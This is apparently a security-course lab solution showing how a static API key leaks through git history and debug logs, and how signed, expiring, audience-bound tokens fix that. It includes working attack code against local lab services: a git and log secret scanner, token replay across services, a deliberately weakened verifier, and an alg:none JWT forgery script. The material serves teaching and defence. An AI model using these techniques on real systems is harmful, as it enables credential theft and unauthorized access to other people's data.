# Solution — Lab 15a From a leaked static API key to short-lived, audience-bound tokens

> **Spoiler warning.** This walks through all three credential thefts, every check in `verify()`, the three "break it on purpose" experiments (including an `alg: none` forgery), and a config-only key rotation. Try the hints in [LAB.md](LAB.md) first.
>
> **Time to follow along:** 45–60 minutes. **Where to run it:** any shell with Python 3 (stdlib) and `git`; `curl` is optional (Linux or macOS). All commands run from the lab directory:
> `cd modules/15-identity-at-scale/labs/short-lived-tokens`
>
> The walkthrough uses `/tmp/repo` and `/tmp/app.log` like LAB.md, and ports 20150 (token service), 20151 (billing-api), 20152 (reports-api). Keys, tokens and timestamps are random per run.

---

## 1. The bug in one paragraph

Every internal service accepts one static bearer key (`vulnerable/api_server.py` line 25: `hmac.compare_digest(tok, API_KEY)`). The key never expires, says nothing about *who* is calling or *which* service it's for, and it leaks twice: `vulnerable/seed_repo.sh` commits it in `config/settings.py` and "removes" it in the next commit (so it's still in history), and `vulnerable/client.py` line 11 writes the full `Authorization` header to a DEBUG log. Anyone who finds it once can call **every** service **forever**: billing as well as reports. The fix replaces the key with tokens from a token service that are signed (HMAC-SHA256), expire after `TOKEN_TTL` seconds, and carry `aud` = exactly one service, which the API checks; the old key is simply no longer accepted (revoked).

## 2. Background you need

- **Git never forgets.** A commit that deletes a line still points to a parent commit whose tree has the line. `git log -p --all` shows every added (`+`) and removed (`-`) line in all history; clones, forks, CI caches and GitHub's event stream have it too. Only **revocation/rotation** makes a leaked secret harmless.
- **Bearer token** = whoever holds it is authorised. So the only things that limit a leak are **lifetime** (`exp`), **scope** (`aud`, `scope`), and binding to a key the thief doesn't have (DPoP / mTLS, not in this lab).
- **JWT shape:** `base64url(header).base64url(claims).base64url(signature)`. The header contains `alg` and `kid`. The verifier must **not** let the token choose `alg` (the classic `alg: none` and RS256→HS256 confusion bugs).
- **Clock skew:** verifiers allow a few seconds of difference between clocks, so a token with TTL *T* is accepted until `exp + SKEW`. In this lab `SKEW = 5`.

```
 vulnerable                                    patched
 ──────────                                    ───────
 key in git ─┐                                 key in git ──► not a token: "malformed"
 key in log ─┼─► ANY service, FOREVER          token in log ─► reports-api only, for TTL+SKEW s
             ┘                                 token at billing ─► "audience 'reports-api' is not 'billing-api'"
```

Module README: [§6 Short-lived credentials](../../README.md#6-short-lived-credentials), especially [§6.1](../../README.md#61-why-lifetime-is-a-security-property) and [Lab 15a](../../README.md#lab-15a-static-key--signed-expiring-audience-bound-tokens); for sender-constrained tokens see [§6.3](../../README.md#63-sender-constrained-tokens-closing-the-replay-within-ttl-gap).

> **Note:** the lab generates a random fake key each run. It is shown here as `sk_live_REDACTED_LAB_KEY` so secret scanners (like GitHub push protection) do not flag this file. Your own run will print a real-looking value.

## 3. Step-by-step walkthrough

### Step 1 — Seed the repo and look at the leak

```bash
KEY=sk_live_$(python3 -c 'import secrets;print(secrets.token_hex(16))'); echo "KEY=$KEY"
bash vulnerable/seed_repo.sh /tmp/repo "$KEY"
git -C /tmp/repo log --oneline
cat /tmp/repo/config/settings.py
git -C /tmp/repo log -p --all | grep -n sk_live_
```

```
KEY=sk_live_REDACTED_LAB_KEY
seeded /tmp/repo (2 commits; HEAD has no key)
4d6a769 move API key to env var
d4d5ed5 add reports client
import os
REPORTS_URL = "http://reports.internal"
API_KEY = os.environ["API_KEY"]
14:-API_KEY = "sk_live_REDACTED_LAB_KEY"   # TODO move to env
30:+API_KEY = "sk_live_REDACTED_LAB_KEY"   # TODO move to env
```

`HEAD` is clean. History shows the key twice: added (`+`) in the first commit and removed (`-`) in the second. If you have `gitleaks` or `trufflehog`, `gitleaks detect --source /tmp/repo -v` finds it the same way (neither was installed for this capture).

### Step 2 — The exploit's scanner, and why it uses entropy

`exploit/replay.py` scans every `+`/`-` line of `git log -p --all` with three regexes (`sk_live_...`, `api_key = "..."`, `Bearer ...`) and keeps a match only if its **Shannon entropy** is above 3.5 bits/character:

```bash
python3 -c "
import importlib.util; spec=importlib.util.spec_from_file_location('r','exploit/replay.py')
r=importlib.util.module_from_spec(spec); spec.loader.exec_module(r)
for s in ['sk_live_REDACTED_LAB_KEY','your-api-key-goes-here','xxxxxxxxxxxxxxxxxxxxxxxx',
          'sk_live_REDACTED_LAB_KEY','changeme_changeme_changeme']: print(f'{r.entropy(s):.2f}  {s}')"
```

```
4.25  sk_live_REDACTED_LAB_KEY
3.46  your-api-key-goes-here
-0.00  xxxxxxxxxxxxxxxxxxxxxxxx
1.50  sk_live_REDACTED_LAB_KEY
2.93  changeme_changeme_changeme
```

Real keys are random, so they have high entropy; placeholders, examples and repeated characters don't. The threshold cuts false positives (`api_key = "your-api-key-goes-here"` would match the regex but is rejected at 3.46). The trade-off: a short or low-entropy real secret (a weak password) is missed. Real scanners combine provider-specific patterns, entropy and, where possible, a live validity check.

### Step 3 — Attack the vulnerable setup

```bash
API_KEY=$KEY python3 vulnerable/api_server.py 20151 billing-api & P1=$!
API_KEY=$KEY python3 vulnerable/api_server.py 20152 reports-api & P2=$!
sleep 1
API_KEY=$KEY python3 vulnerable/client.py - http://127.0.0.1:20152 /tmp/app.log
cat /tmp/app.log
python3 exploit/replay.py --repo /tmp/repo --log /tmp/app.log \
  --billing http://127.0.0.1:20151 --reports http://127.0.0.1:20152 --wait 3; echo "rc=$?"
kill $P1 $P2; wait $P1 $P2 2>/dev/null
```

```
client: 200 {"service": "reports-api", "data": "Q3 revenue: $12.4M"}
DEBUG GET http://127.0.0.1:20152/data headers={'Authorization': 'Bearer sk_live_REDACTED_LAB_KEY'}
[1] scanning git history
    found sk_live_REDA... -> billing-api 200 {'service': 'billing-api', 'data': 'card-on-file for 18,204 customers'}
[2] credential from leaked log
    waiting 3.0s so any short-lived token expires...
    replay after expiry -> reports-api 200 {'service': 'reports-api', 'data': 'Q3 revenue: $12.4M'}
[3] same credential, wrong audience
    -> billing-api 200 {'service': 'billing-api', 'data': 'card-on-file for 18,204 customers'}
EXPLOIT SUCCEEDED (git-history key, expired replay, cross-audience replay)
rc=0
```

**Blast radius:** a key committed for the *reports* client opens *billing* (card data). It works after any wait, from anywhere, and the API can't even tell who used it (no caller in the response). One leak = every service, forever.

### Step 4 — Run the patched setup

```bash
export SIGNING_KEY=$(python3 -c 'import secrets;print(secrets.token_hex(32))') SIGNING_KID=k1 \
       CLIENT_SECRET_REPORTS_UI=$(python3 -c 'import secrets;print(secrets.token_hex(16))') TOKEN_TTL=1
python3 patched/token_service.py 20150 & P0=$!
python3 patched/api_server.py 20151 billing-api & P1=$!
python3 patched/api_server.py 20152 reports-api & P2=$!
sleep 1
python3 patched/client.py http://127.0.0.1:20150 http://127.0.0.1:20152 /tmp/patched.log
cat /tmp/patched.log
```

```
client: 200 {"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
DEBUG GET http://127.0.0.1:20152/data headers={'Authorization': 'Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6ImsxIn0.eyJpc3MiOiJodHRwczovL3Rva2Vucy5hY21lLmludGVybmFsIiwic3ViIjoicmVwb3J0cy11aSIsImF1ZCI6InJlcG9ydHMtYXBpIiwiaWF0IjoxNzk4MDU4NjM2LCJuYmYiOjE3OTgwNTg2MzYsImV4cCI6MTc5ODA1ODYzNywianRpIjoiMDczNjkyYjA0YWJiOGY0ZCIsInNjb3BlIjoicmVhZCJ9.0tlrhN04yLmB2bX3Ykq6efVWRKiUHggi1yRi2LxHOv4'}
```

The log **still leaks** — on purpose. What leaks is now worth very little. Decode it:

```bash
TOK=$(sed -n "s/.*Bearer \([^']*\)'.*/\1/p" /tmp/patched.log | tail -1)
for i in 1 2; do echo "$TOK" | cut -d. -f$i | python3 -c "import sys,base64;s=sys.stdin.read().strip();print(base64.urlsafe_b64decode(s+'='*(-len(s)%4)).decode())"; done
```

```
{"alg":"HS256","typ":"JWT","kid":"k1"}
{"iss":"https://tokens.acme.internal","sub":"reports-ui","aud":"reports-api","iat":1798058636,"nbf":1798058636,"exp":1798058637,"jti":"073692b04abb8f4d","scope":"read"}
```

`exp - iat = 1` second (`TOKEN_TTL=1`), `aud` is one service, `sub` names the caller, `jti` is a unique ID for logging.

Probe it by hand, **immediately** (within TTL + SKEW = 6 s):

```bash
curl -s -H "Authorization: Bearer $TOK" http://127.0.0.1:20152/data; echo
curl -s -H "Authorization: Bearer $TOK" http://127.0.0.1:20151/data; echo
curl -s -H "Authorization: Bearer $KEY" http://127.0.0.1:20151/data; echo
curl -s -X POST -d "{\"client_id\":\"reports-ui\",\"client_secret\":\"$CLIENT_SECRET_REPORTS_UI\",\"audience\":\"billing-api\"}" http://127.0.0.1:20150/token; echo
curl -s -X POST -d '{"client_id":"reports-ui","client_secret":"guess","audience":"reports-api"}' http://127.0.0.1:20150/token; echo
```

```
{"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
{"error": "invalid token: audience 'reports-api' is not 'billing-api'"}
{"error": "invalid token: malformed"}
{"error": "audience not allowed for this client"}
{"error": "invalid_client"}
```

1. **Live replay within the window works.** That's the gap short TTLs don't close (see §5 "not covered").
2. Wrong audience: rejected even while fresh.
3. The old static key isn't a token at all: revoked by design.
4. Even with the real client secret, reports-ui can't *ask* for a billing token: the token service has a per-client audience allowlist.
5. Wrong client secret: no token.

Now the full exploit, with `--wait 7` so the token is past `exp + SKEW`:

```bash
python3 exploit/replay.py --repo /tmp/repo --log /tmp/patched.log \
  --billing http://127.0.0.1:20151 --reports http://127.0.0.1:20152 --wait 7; echo "rc=$?"
kill $P0 $P1 $P2; wait $P0 $P1 $P2 2>/dev/null
```

```
[1] scanning git history
    found sk_live_REDA... -> billing-api 401 {'error': 'invalid token: malformed'}
[2] credential from leaked log
    waiting 7.0s so any short-lived token expires...
    replay after expiry -> reports-api 401 {'error': 'invalid token: expired'}
[3] same credential, wrong audience
    -> billing-api 401 {'error': "invalid token: audience 'reports-api' is not 'billing-api'"}
EXPLOIT FAILED
rc=1
```

Each move fails for a different reason. Note move 3: the token is also expired, but `verify()` checks `aud` before `exp`, so the audience error is what you see.

### Step 5 — Each check in `verify()` and the attack it stops (LAB.md Step 3)

| Check in `patched/tokens.py` | Line | Attack it stops |
|---|---|---|
| `token.split(".")` + JSON decode, else `malformed` | 55–61 | Old static key / garbage presented as a token |
| `alg != "HS256"` → reject (alg fixed by verifier) | 62–63 | `alg: none` forgery; algorithm confusion |
| `kid` must be a known key | 64–66 | Tokens signed with retired keys (post-rotation); attacker-chosen key IDs |
| constant-time HMAC compare | 67–68 | Forged/modified claims (e.g. changing `aud` or `exp`); timing side-channel on the signature |
| `iss == ISSUER` | 69–70 | Tokens from another issuer that happens to share a key |
| `aud == this service` | 71–72 | Cross-service replay (reports token at billing) |
| `now > exp + SKEW` → expired | 73–74 | Replay of old tokens from logs, backups, caches |
| `now + SKEW < nbf` → not yet valid | 75–76 | Pre-dated tokens minted for later use |

### Step 6 — Break it on purpose (LAB.md Step 4)

Make two broken copies of `patched/` in a scratch dir (lab files untouched):

```bash
S=$(mktemp -d); cp -r patched "$S/noaud"; cp -r patched "$S/algnone"
python3 - "$S/noaud/tokens.py" "$S/algnone/tokens.py" <<'EOF'
import sys
a, b = sys.argv[1:]
s = open(a).read()
old = '''    if claims.get("aud") != audience:
        raise InvalidToken(f"audience {claims.get('aud')!r} is not {audience!r}")
'''
assert old in s; open(a, "w").write(s.replace(old, "    # BROKEN: aud check removed\n"))
s = open(b).read()
old = '''    if header.get("alg") != "HS256":
        raise InvalidToken("unexpected alg")
    key = keys.get(header.get("kid"))
    if key is None:
        raise InvalidToken("unknown kid")
    if not hmac.compare_digest(sig, hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest()):
        raise InvalidToken("bad signature")
'''
new = '''    alg = header.get("alg")                       # BROKEN: alg chosen by the token
    if alg != "none":
        key = keys.get(header.get("kid"))
        if key is None:
            raise InvalidToken("unknown kid")
        if not hmac.compare_digest(sig, hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest()):
            raise InvalidToken("bad signature")
'''
assert old in s; open(b, "w").write(s.replace(old, new))
EOF
# helper: start token service + both APIs from DIR with TTL, run the exploit with WAIT, stop them
run() { : > "$S/b.log"
  TOKEN_TTL=$2 python3 $1/token_service.py 20150 & A=$!
  python3 $1/api_server.py 20151 billing-api & B=$!
  python3 $1/api_server.py 20152 reports-api & C=$!
  sleep 1
  python3 $1/client.py http://127.0.0.1:20150 http://127.0.0.1:20152 "$S/b.log" >/dev/null
  python3 exploit/replay.py --repo /tmp/repo --log "$S/b.log" --billing http://127.0.0.1:20151 --reports http://127.0.0.1:20152 --wait $3; echo "rc=$?"
  kill $A $B $C; wait $A $B $C 2>/dev/null; }
```

(`SIGNING_KEY`, `SIGNING_KID` and `CLIENT_SECRET_REPORTS_UI` must still be exported from Step 4.)

**(a) Remove the `aud` check.**

```bash
run "$S/noaud" 1 0
run "$S/noaud" 1 7
```

```
[1] scanning git history
    found sk_live_REDA... -> billing-api 401 {'error': 'invalid token: malformed'}
[2] credential from leaked log
    replay after expiry -> reports-api 200 {'service': 'reports-api', 'caller': 'reports-ui', 'data': 'Q3 revenue: $12.4M'}
[3] same credential, wrong audience
    -> billing-api 200 {'service': 'billing-api', 'caller': 'reports-ui', 'data': 'card-on-file for 18,204 customers'}
EXPLOIT SUCCEEDED (expired replay, cross-audience replay)
rc=0
[1] scanning git history
    found sk_live_REDA... -> billing-api 401 {'error': 'invalid token: malformed'}
[2] credential from leaked log
    waiting 7.0s so any short-lived token expires...
    replay after expiry -> reports-api 401 {'error': 'invalid token: expired'}
[3] same credential, wrong audience
    -> billing-api 401 {'error': 'invalid token: expired'}
EXPLOIT FAILED
rc=1
```

With no wait (`--wait 0`, as LAB.md step 4 says), billing accepts the reports token: the cross-audience replay succeeds. (The label "replay after expiry" is the exploit's fixed text; with no wait the token isn't expired yet.) With `--wait 7`, the expiry check still saves you, because the controls are layered. That's why this experiment needs `--wait 0`: a missing `aud` check only shows up inside the TTL window.

**(b) `TOKEN_TTL=3600`, real patched code.**

```bash
run patched 3600 7
```

```
[1] scanning git history
    found sk_live_REDA... -> billing-api 401 {'error': 'invalid token: malformed'}
[2] credential from leaked log
    waiting 7.0s so any short-lived token expires...
    replay after expiry -> reports-api 200 {'service': 'reports-api', 'caller': 'reports-ui', 'data': 'Q3 revenue: $12.4M'}
[3] same credential, wrong audience
    -> billing-api 401 {'error': "invalid token: audience 'reports-api' is not 'billing-api'"}
EXPLOIT SUCCEEDED (expired replay)
rc=0
```

A one-hour token from a log is still good after 7 seconds. The audience binding still protects billing.

**(c) Let the token choose `alg`, and forge with `alg: none`.**

```bash
cat > "$S/forge_none.py" <<'EOF'
import base64, json, sys, time, urllib.request, urllib.error
b = lambda d: base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
now = int(time.time())
tok = b({"alg": "none", "typ": "JWT"}) + "." + b({"iss": "https://tokens.acme.internal", "sub": "attacker",
        "aud": "billing-api", "iat": now, "nbf": now, "exp": now + 86400 * 365}) + "."
print("forged:", tok[:60] + "...")
req = urllib.request.Request(sys.argv[1] + "/data", headers={"Authorization": "Bearer " + tok})
try:
    with urllib.request.urlopen(req, timeout=5) as r: print(r.status, r.read().decode())
except urllib.error.HTTPError as e: print(e.code, e.read().decode())
EOF
python3 patched/api_server.py 20151 billing-api & B=$!; sleep 1
echo "-- real patched"; python3 "$S/forge_none.py" http://127.0.0.1:20151
kill $B; wait $B 2>/dev/null
python3 "$S/algnone/api_server.py" 20151 billing-api & B=$!; sleep 1
echo "-- broken: alg from header"; python3 "$S/forge_none.py" http://127.0.0.1:20151
kill $B; wait $B 2>/dev/null
```

```
-- real patched
forged: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpc3MiOiJodHRwczovL3Rv...
401 {"error": "invalid token: unexpected alg"}
-- broken: alg from header
forged: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJpc3MiOiJodHRwczovL3Rv...
200 {"service": "billing-api", "caller": "attacker", "data": "card-on-file for 18,204 customers"}
```

No key needed: the attacker writes any `sub`, `aud` and a one-year `exp`, with an empty signature. All the other checks pass because they trust claims the signature no longer protects. That's why line 62 fixes the algorithm.

### Step 7 — Rotate the signing key without downtime (LAB.md Step 5)

Rotation is a **configuration** change; no code is edited. Each API loads every key it accepts from `VERIFY_KEYS`, and `verify()` picks one by the token's `kid` header:

```python
def load_keys(env=os.environ) -> dict:
    spec = env.get("VERIFY_KEYS", "").strip()
    if not spec:                                   # back-compat: single key
        return {env.get("SIGNING_KID", "k1"): bytes.fromhex(env["SIGNING_KEY"])}
    keys = {}
    for item in spec.split(","):                   # "k1:<hex>,k2:<hex>"
        kid, sep, hexkey = item.strip().partition(":")
        ...                                        # bad/duplicate kid, non-hex or < 32-byte key -> refuse to start
        keys[kid] = key
    return keys
```

The token service still signs with exactly one key (`SIGNING_KEY` / `SIGNING_KID`). Run the three phases against reports-api, with `TOKEN_TTL=60` so the first token is still alive at the end (stop the Step 4/6 servers first):

```bash
K1=$SIGNING_KEY                                    # the key from Step 4
K2=$(python3 -c 'import secrets;print(secrets.token_hex(32))')
export TOKEN_TTL=60
replay() { TOK=$(sed -n "s/.*Bearer \([^']*\)'.*/\1/p" "$1" | head -1); curl -s -H "Authorization: Bearer $TOK" http://127.0.0.1:20152/data; echo; }
kid() { sed -n "s/.*Bearer \([^.]*\)\..*/\1/p" "$1" | head -1 | python3 -c "import sys,base64,json;s=sys.stdin.read().strip();print(json.loads(base64.urlsafe_b64decode(s+'='*(-len(s)%4)))['kid'])"; }

echo "-- phase 0: issuer k1, API accepts k1"
SIGNING_KEY=$K1 SIGNING_KID=k1 python3 patched/token_service.py 20150 & TS=$!
VERIFY_KEYS="k1:$K1" python3 patched/api_server.py 20152 reports-api & API=$!
sleep 1
: > /tmp/rot-k1.log; python3 patched/client.py http://127.0.0.1:20150 http://127.0.0.1:20152 /tmp/rot-k1.log
echo "token kid: $(kid /tmp/rot-k1.log)"

echo "-- phase 1: API accepts k1 AND k2 (issuer still k1)"
kill $API; wait $API 2>/dev/null
VERIFY_KEYS="k1:$K1,k2:$K2" python3 patched/api_server.py 20152 reports-api & API=$!
sleep 1
replay /tmp/rot-k1.log

echo "-- phase 2: issuer switched to k2"
kill $TS; wait $TS 2>/dev/null
SIGNING_KEY=$K2 SIGNING_KID=k2 python3 patched/token_service.py 20150 & TS=$!
sleep 1
: > /tmp/rot-k2.log; python3 patched/client.py http://127.0.0.1:20150 http://127.0.0.1:20152 /tmp/rot-k2.log
echo "token kid: $(kid /tmp/rot-k2.log)"
replay /tmp/rot-k1.log

echo "-- phase 3: k1 retired from the API"
kill $API; wait $API 2>/dev/null
VERIFY_KEYS="k2:$K2" python3 patched/api_server.py 20152 reports-api & API=$!
sleep 1
replay /tmp/rot-k2.log
replay /tmp/rot-k1.log
kill $TS $API; wait $TS $API 2>/dev/null
```

```
-- phase 0: issuer k1, API accepts k1
client: 200 {"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
token kid: k1
-- phase 1: API accepts k1 AND k2 (issuer still k1)
{"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
-- phase 2: issuer switched to k2
client: 200 {"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
token kid: k2
{"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
-- phase 3: k1 retired from the API
{"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
{"error": "invalid token: unknown kid"}
```

```
            issuer signs with   API VERIFY_KEYS   old k1 token   new tokens
 phase 0    k1                  k1                OK             (k1) OK
 phase 1    k1                  k1,k2             OK             (k1) OK
 phase 2    k2                  k1,k2             OK (in flight) (k2) OK
 phase 3    k2                  k2                unknown kid    (k2) OK      <- only after max TTL + SKEW
```

The legitimate client never failed, and the `k1` token issued before the switch kept working through phase 2. Phase 3 here runs early on purpose, to show what retiring a key does to a token that is still alive: `unknown kid`. In production you start phase 3 only after *max TTL + SKEW* (here 60 + 5 s), when every `k1` token has expired anyway. In a real deployment each "restart" is a rolling restart of the replicas with the new config.

**The wrong order breaks things.** Switch the issuer to `k2` *before* the APIs know `k2`, and every new token fails:

```bash
SIGNING_KEY=$K2 SIGNING_KID=k2 python3 patched/token_service.py 20150 & TS=$!
VERIFY_KEYS="k1:$K1" python3 patched/api_server.py 20152 reports-api & API=$!
sleep 1
TOK=$(curl -s -X POST -d "{\"client_id\":\"reports-ui\",\"client_secret\":\"$CLIENT_SECRET_REPORTS_UI\",\"audience\":\"reports-api\"}" http://127.0.0.1:20150/token \
      | python3 -c "import sys,json;print(json.load(sys.stdin)['access_token'])")
curl -s -H "Authorization: Bearer $TOK" http://127.0.0.1:20152/data; echo
kill $TS $API; wait $TS $API 2>/dev/null
```

```
{"error": "invalid token: unknown kid"}
```

So the order is: (1) deploy **verifiers** with both keys, (2) switch the **issuer** to `k2`, (3) wait at least *max TTL + SKEW*, (4) remove `k1` from the verifiers.

Why the wait is TTL **plus SKEW**: `verify()` accepts a token until `exp + SKEW`. On the library directly:

```bash
python3 - <<'EOF'
import sys, secrets, time
sys.path.insert(0, "patched")
from tokens import issue, verify, InvalidToken
old = secrets.token_bytes(32)
def check(label, tok, keys, now=None):
    try:
        c = verify(tok, keys, "reports-api", now=now); print(f"{label:46} OK   sub={c['sub']} kid-set={sorted(keys)}")
    except InvalidToken as e:
        print(f"{label:46} FAIL {e}  kid-set={sorted(keys)}")
t = issue("reports-ui", "reports-api", 1, old, "k1"); now = time.time()
check("TTL=1: at +5s (inside SKEW)", t, {"k1": old}, now=now + 5)
check("TTL=1: at +7s", t, {"k1": old}, now=now + 7)
EOF
```

```
TTL=1: at +5s (inside SKEW)                    OK   sub=reports-ui kid-set=['k1']
TTL=1: at +7s                                  FAIL expired  kid-set=['k1']
```

A 1-second token is still accepted 5 s later, so a key can only be retired once `TTL + SKEW` has passed since the last token it signed.

## 4. The exploit, explained line by line

```python
PATTERNS = [re.compile(r"sk_live_[A-Za-z0-9]{20,}"),
            re.compile(r"""(?i)(?:api[_-]?key|token|secret)\s*[=:]\s*["']([^"'\s]{16,})["']"""),
            re.compile(r"Bearer\s+([A-Za-z0-9._\-]{16,})")]
```
A provider-specific prefix, a generic `name = "value"` assignment, and bearer headers.

```python
out = subprocess.run(["git", "-C", repo, "log", "-p", "--all", "--no-color"], ...).stdout
for line in out.splitlines():
    if not line.startswith(("+", "-")): continue
    ... if entropy(cand) > 3.5: found.add(cand)
```
Every diff line in every branch, including **removed** lines. This is exactly why "we removed it in the next commit" doesn't help.

```python
for s in git_secrets(a.repo):
    code, body = call(a.billing, s)            # move 1: use the history key at billing
...
m = re.search(r"Bearer ([^'\"\s]+)", line)     # move 2: pull credentials out of the DEBUG log
time.sleep(a.wait)                             #         wait past any short TTL
code, body = call(a.reports, c)                #         replay at the intended service
code, body = call(a.billing, c)                # move 3: replay at a different service
```
Any 200 with data counts as a win.

## 5. The fix, explained

| Property | Vulnerable | Patched | Code |
|---|---|---|---|
| Credential | one static `sk_live_` key | signed token per request | `tokens.issue()` / `token_service.py` |
| Lifetime | forever | `TOKEN_TTL` (lab 1 s; prod 5–60 min) | `"exp": now + ttl`, checked in `verify()` |
| Audience | every service | exactly one (`aud`) | API passes `audience=SERVICE` |
| Who may get what | — | per-client audience allowlist | `CLIENTS["reports-ui"]["audiences"]` |
| Caller identity | anonymous | `sub`, returned and loggable | `claims["sub"]` |
| Old key | accepted | not a token → `malformed` | APIs no longer read `API_KEY` |
| Algorithm | — | fixed to HS256 | `tokens.py` line 62 |
| Rotation | change the key everywhere at once | config only: `VERIFY_KEYS` holds several keys, `kid` picks one | `load_keys()` in `api_server.py`; `keys.get(header.get("kid"))` |

**What it does NOT cover:**

- **Replay within TTL + SKEW.** Step 4 showed a fresh stolen token works. Fix with sender-constrained tokens (DPoP, RFC 9449; mTLS-bound, RFC 8705), or a `jti` replay cache for one-time tokens.
- **The client secret** that reports-ui uses at the token service is still long-lived. Replace it with workload identity (projected SA token, SPIFFE SVID, cloud instance identity) — Labs 15b/15c.
- **HMAC = every verifier can mint.** Any API holding `SIGNING_KEY` can issue tokens for every other API. Use asymmetric signatures (Ed25519/ES256) with a JWKS endpoint.
- **The log leak itself.** Fix the DEBUG header logging (redact `Authorization`) and **purge the key from history** (`git filter-repo`) for hygiene — but only revocation made the git leak harmless.
- **No per-request authorization beyond `aud`.** `scope` is issued (`"read"`) but not checked by the APIs.

## 6. Verify

```bash
bash test.sh; echo "rc=$?"
```

```
== vulnerable: one static key everywhere
[1] scanning git history
    found sk_live_REDA... -> billing-api 200 {'service': 'billing-api', 'data': 'card-on-file for 18,204 customers'}
[2] credential from leaked log
    waiting 3.0s so any short-lived token expires...
    replay after expiry -> reports-api 200 {'service': 'reports-api', 'data': 'Q3 revenue: $12.4M'}
[3] same credential, wrong audience
    -> billing-api 200 {'service': 'billing-api', 'data': 'card-on-file for 18,204 customers'}
EXPLOIT SUCCEEDED (git-history key, expired replay, cross-audience replay)
== patched: short-lived signed audience-bound tokens; static key revoked
client: 200 {"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
[1] scanning git history
    found sk_live_REDA... -> billing-api 401 {'error': 'invalid token: malformed'}
[2] credential from leaked log
    waiting 7.0s so any short-lived token expires...
    replay after expiry -> reports-api 401 {'error': 'invalid token: expired'}
[3] same credential, wrong audience
    -> billing-api 401 {'error': "invalid token: audience 'reports-api' is not 'billing-api'"}
EXPLOIT FAILED
== patched: signing-key rotation k1 -> k2 by config only (VERIFY_KEYS / SIGNING_KEY)
    phase 2, in-flight k1 token: 200 {"service": "reports-api", "caller": "reports-ui", "data": "Q3 revenue: $12.4M"}
    phase 3, k1 retired, k1 token: 401 {"error": "invalid token: unknown kid"}
    k2 tokens verified in phases 2 and 3: legit client never failed
PASS
rc=0
```

`test.sh` takes about 12 seconds (two deliberate waits). It runs three scenarios: the exploit against the vulnerable setup (must succeed), the exploit against the patched setup (must fail, while the legit client still works), and a `k1` → `k2` signing-key rotation done purely through `VERIFY_KEYS` / `SIGNING_KEY` (the legit client must work in every phase, an in-flight `k1` token must verify until `k1` is retired, and must get `unknown kid` after). It uses ports 20150–20152 and a temp dir, and kills its servers on exit. Stop your own servers on those ports first.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `KeyError: 'SIGNING_KEY'` / `'CLIENT_SECRET_REPORTS_UI'` / `'API_KEY'` | Env var not exported in this shell | `export` them (Step 4) or prefix the command (`API_KEY=$KEY python3 ...`) |
| `OSError: [Errno 98] Address already in use` | Servers from an earlier step still running | `kill` the PIDs you saved; `ss -ltnp \| grep 2015` |
| `found` nothing in step [1] | Key is too short/low-entropy, or you scanned `HEAD` only | Use the LAB.md key format; the scanner reads `git log -p --all` |
| Patched exploit says `EXPLOIT SUCCEEDED (expired replay)` | `TOKEN_TTL` left at a large value, or `--wait` < TTL + 5 s skew | `TOKEN_TTL=1` and `--wait 7` |
| Removing the `aud` check "doesn't break anything" | The token already expired during `--wait 7` | Use `--wait 0` (Step 6a) |
| `client.py` gets `HTTP Error 401: Unauthorized` from the token service | `CLIENT_SECRET_REPORTS_UI` differs between token service and client | Export it once, then start both from that shell |
| After rotation, clients get `unknown kid` | You dropped the old key before max TTL + SKEW, or switched the issuer before the APIs had the new key | Order: add the new key to `VERIFY_KEYS` → switch `SIGNING_KEY`/`SIGNING_KID` → wait → drop the old key |
| API exits with `VERIFY_KEYS: bad or duplicate entry ...` | Wrong format, e.g. `k1=<hex>` or a space-separated list | `VERIFY_KEYS="k1:<hex>,k2:<hex>"` (colon inside, comma between) |

## 8. Check your understanding

<details><summary>1. The key was removed in the very next commit. Why did that not help, and what does?</summary>

Git keeps the old commit and its blob; `git log -p --all`, clones, forks, CI caches and push-event scrapers all have it. Only revoking/rotating the key makes it harmless (rewriting history is hygiene on top).
</details>

<details><summary>2. A token from the patched log is replayed 2 seconds after it was issued (TTL=1). Does it work? Why?</summary>

Yes, at reports-api only. The verifier allows `exp + SKEW` (1 + 5 s). Short TTL limits how long a leak is useful; it doesn't stop live replay. Sender-constrained tokens (DPoP / mTLS binding) do.
</details>

<details><summary>3. Why must the verifier, not the token, decide the algorithm?</summary>

If `alg` comes from the header, an attacker sets `alg: none` (no signature) or switches RS256→HS256 using the public key as an HMAC secret, and forges any claims. Step 6c forged a billing token with no key at all.
</details>

<details><summary>4. With HMAC tokens, what can a compromised reports-api do that it couldn't with asymmetric tokens?</summary>

It holds the signing key, so it can mint valid tokens for billing-api (any `aud`, any `sub`). With Ed25519/ES256 and a JWKS, APIs only hold public keys and can verify but not mint.
</details>

<details><summary>5. In what order do you rotate the signing key without downtime, and what's the minimum wait?</summary>

Add the new key to all verifiers → switch the issuer to the new `kid` → wait at least the maximum token TTL plus clock skew → remove the old key from the verifiers.
</details>
